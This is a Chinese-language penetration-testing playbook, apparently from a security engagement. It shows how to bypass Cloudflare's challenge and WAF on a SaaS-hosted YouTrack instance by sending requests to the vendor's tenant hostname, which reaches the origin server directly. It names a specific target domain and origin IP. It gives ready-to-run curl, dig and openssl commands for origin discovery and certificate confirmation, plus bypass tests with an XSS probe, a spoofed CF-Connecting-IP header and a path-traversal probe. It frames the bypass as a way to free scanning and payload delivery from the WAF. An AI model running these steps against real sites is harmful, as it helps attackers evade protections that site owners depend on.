# Cloudflare 前置的 SaaS 实例 → 厂商自有租户主机名直连绕过 CF 挑战/WAF

适用形态：产品由 SaaS 厂商托管（YouTrack Cloud、Jira Cloud 这类），客户 P0 域名 CNAME 到厂商并**自己套了 Cloudflare**，
而厂商同时给了一条**它自己域名下的租户入口**（如 `safetrade.youtrack.cloud`）。后者通常 CNAME 到厂商 region 域名，
直连源站、不经客户 CF ⇒ 同一实例上有两个可用 Host，一个在 CF 后面，一个不在。

## 0. 前置条件

- 匿名即可，无需账号。
- 客户域在 CF 后（`server: cloudflare` + `cf-ray`）。
- 厂商租户主机名**公网可解析**（有些租户只能内网，那就没戏）。
- 执行机有系统代理/Clash 时必须 `curl --noproxy '*'`，否则 `--resolve` 与 SNI 被代理吞掉，只会看到 CF 403 假阴性。

找第二入口的几条路：
- `dig +short CNAME <客户域>` → 指到厂商 region 域名，取 tenant label 反推 `<tenant>.<vendor-domain>`。
- 证书 CT 日志 / `crt.sh` 反查同一实例的其他 SAN。
- 应用自吐的链接：邀请邮件、`/help`、`/api/openapi.json` 的 `servers.url`、Hub 登录跳转的 `Location`。
- 厂商文档里"Cloud 实例访问地址"格式（YouTrack 即 `<tenant>.youtrack.cloud` → `de.region.myjetbrains.com`）。

## 1. 一击定性：首页 sha256 对照

长度会骗人，必须比 sha256。

```bash
export UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CF=https://project.safe.trade        # 客户域（走 CF）
ORIGIN=https://safetrade.youtrack.cloud   # 厂商租户域（直连源站）

for H in "$CF" "$ORIGIN"; do
  curl -sS --noproxy '*' -A "$UA" -D /tmp/h.$$ -o /tmp/b.$$ "$H/"
  echo "== $H"; grep -iE '^(HTTP/|server:|cf-ray:)' /tmp/h.$$; \
  stat -c%s /tmp/b.$$; sha256sum /tmp/b.$$ | cut -d' ' -f1
done
```

判据：
- CF 域：`HTTP/2 200`、`server: cloudflare`、有 `cf-ray`、sha256 = X。
- 厂商域：`HTTP/2 200`、`server: YouTrack`（无 `cf-ray`）、sha256 **相同** ⇒ 同实例、未过 CF。
- 若厂商域返回 301/302 到客户域，说明该租户绑定了自定义域做强制跳转，此路不通（记录为 negative）。

## 2. 加固"同一实例"证据：API 响应逐字比

首页 sha 相同可能只是同一份静态资源。再比三处：

```bash
C=(curl -sS --noproxy '*' -A "$UA")
"${C[@]}" "$CF/hub/api/rest/settings"       >/tmp/a1; "${C[@]}" "$ORIGIN/hub/api/rest/settings"       >/tmp/b1
"${C[@]}" "$CF/hub/api/rest/users/me"       >/tmp/a2; "${C[@]}" "$ORIGIN/hub/api/rest/users/me"       >/tmp/b2
"${C[@]}" "$CF/api/openapi.json"            >/tmp/a3; "${C[@]}" "$ORIGIN/api/openapi.json"            >/tmp/b3
cmp /tmp/a1 /tmp/b1 && cmp /tmp/a2 /tmp/b2 && echo "settings/users 逐字一致"
diff /tmp/a3 /tmp/b3 | head    # openapi 只应差 servers.url 里的 Host
```

本环境实测：`/hub/api/rest/users/me` 两路都回同一个 guest `b1230c5b`；`/hub/api/rest/settings` 逐字相同；
`/api/openapi.json` 仅 `servers.url` 随 Host 变化。这就是"同一后端、两个入口"的硬证据。

## 3. 源站 IP 归属确认（CF 后面的真源站）

不要只信 DNS。用 Origin CA 证书反证：

```bash
IP=$(dig +short safetrade.youtrack.cloud | tail -1)   # 本例 52.28.82.191
openssl s_client -connect $IP:443 -servername project.safe.trade </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
# → issuer/subject 含 CloudFlare Origin CA，SAN DNS:*.safe.trade  ⇒ 确认是 CF 回源目标

openssl s_client -connect $IP:443 -servername safetrade.youtrack.cloud </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -ext subjectAltName
# → Let's Encrypt *.youtrack.cloud  ⇒ 同一台机两个 vhost

# 再把客户域强行指到该 IP，首页应与 CF 清洁请求逐字节一致
curl -sS --noproxy '*' --resolve project.safe.trade:443:$IP -A "$UA" https://project.safe.trade/ | sha256sum
host $IP   # 本例 PTR = ec2-...eu-central-1.compute.amazonaws.com（AWS 德国区）
```

## 4. 绕过演示：四条 CF 规则逐条对照

同 UA、同 path、同请求体，只换 Host。

| 测试 | CF 域结果 | 厂商域名结果 |
|---|---|---|
| `UA: python-requests/2.31` `GET /` | 403 / 5663B / Attention Required(challenge) / cf-ray | 200 / 3905B，sha 与清洁首页相同 |
| `GET /?x=%3Cscript%3Ealert(1)%3C%2Fscript%3E` | 403 | 200 |
| `GET /..;/` | 403（CF 路径规范化规则） | 400 / 54B（应用层自己拒，非 WAF） |
| `-H 'CF-Connecting-IP: 1.2.3.4'` `GET /` | 403 | 200 |

```bash
for P in "/?x=%3Cscript%3Ealert(1)%3C%2Fscript%3E" "/..;/"; do
  echo "--- $P"
  curl -sS --noproxy '*' -o /dev/null -w 'CF   %{http_code} %{size_download}\n' -A "$UA" "$CF$P"
  curl -sS --noproxy '*' -o /dev/null -w 'ORIG %{http_code} %{size_download}\n' -A "$UA" "$ORIGIN$P"
done
```

注意 `/..;/` 在源站返回 400 是**应用/容器层**行为，不代表绕过失败——它证明请求确实穿过了 CF、抵达源站
（CF 那边同一路径是 403 challenge）。

## 5. 边界：绕的是边缘，不是应用

必做，否则会把任务方向带偏。用同一批请求比两路的应用层语义：

- `/api/users/me` 两路都 401；
- `/api/files/1-1?sign=1` 两路都 500 且回显同一个 Java 类名；
- `/hub/api/rest/permissions` 两路都 200 且响应体逐字相同；
- Hub 登录失败计数**共享**：CF 侧试 2 次 + 直连试 2 次 ⇒ 第 4 次即 `hub-throttling-rate-exceeded`；
- restore/其余匿名接口两路语义一致，无额外 captcha。

结论口径：这是一个"WAF/挑战绕过"（waf），价值在于把自动化扫描、payload 投递、原始 HTTP 构造从 CF 手里解放出来，
把后续漏洞（CORS 反射、files 枚举 oracle 等）的复现成本降为零；它不提升任何越权面。

## 6. 失败时的常见原因

1. **走了代理**：`--resolve` 被 CONNECT 吞掉、DNS 被 fake-ip 改写 → 永远只见 CF 403。必须 `--noproxy '*'`。
2. **只比长度**：不同 pod / 缓存变体会让长度相同而内容不同，或反之。用 sha256。
3. **厂商域名强制跳转**：部分租户把 `*.vendor.cloud` 301 到自定义域，等于该租户已绑域，此绕过不成立。
4. **厂商域名仅内网可解析**（私有 DNS / split-horizon），公网拿不到 A 记录。
5. **CF 只对特定路径挑战**：有的站只对 `/admin`、登录接口上挑战，首页 200 会误判"CF 没开"。要用真正被拦的 path 做对照。
6. **把 400/404 当成"没通"**：源站侧 4xx 往往正是"已穿透 CF"的正向证据，判据是两路状态码/体积不同且源站侧为应用层响应。